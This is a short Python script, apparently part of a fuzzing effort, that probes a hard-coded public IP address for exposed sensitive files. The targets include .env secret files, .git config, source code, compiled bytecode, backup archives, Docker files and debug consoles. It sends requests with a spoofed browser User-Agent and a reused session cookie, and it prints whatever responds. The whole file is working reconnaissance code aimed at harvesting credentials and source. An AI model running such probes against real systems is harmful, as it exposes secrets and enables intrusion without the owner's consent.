import urllib.request, urllib.error, time
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=open('fuzz/lsid.txt').read().strip()
paths=["/app.py","/server.py","/main.py","/wsgi.py","/lumora.py","/backend.py","/routes.py","/api.py","/config.py","/models.py","/init.py","/views.py","/app.pyc","/__pycache__/app.cpython-311.pyc","/__pycache__/app.cpython-312.pyc","/Dockerfile","/docker-compose.yml","/requirements.txt","/Procfile","/Makefile","/backup.zip","/app.zip","/src.zip","/lumora.zip","/site.zip","/source.zip","/src.tar.gz","/app.tar.gz","/sitemap.xml","/healthz","/health","/metrics","/debug","/console","/traceback","/status","/api/health","/api/status","/api/debug","/.git/HEAD","/.git/config","/.DS_Store","/favicon.ico","/robots.txt","/.env","/.env.local","/.env.production","/.env.prod","/.env.dev","/.env.bak","/.env.old","/.env~"]
for p in paths:
    r=urllib.request.Request(B+p, headers={"User-Agent":UA,"Cookie":"lsid="+lsid})
    time.sleep(0.35)
    try:
        with urllib.request.urlopen(r, timeout=20) as resp:
            b=resp.read(200).decode('utf8','replace')
            print(p, resp.status, len(b), b[:60].replace('\n',' '))
    except urllib.error.HTTPError as e:
        if e.code!=404: print(p, e.code, e.read(120).decode('utf8','replace')[:80].replace('\n',' '))
    except Exception as e:
        print(p, "ERR", str(e)[:50])
print("done")
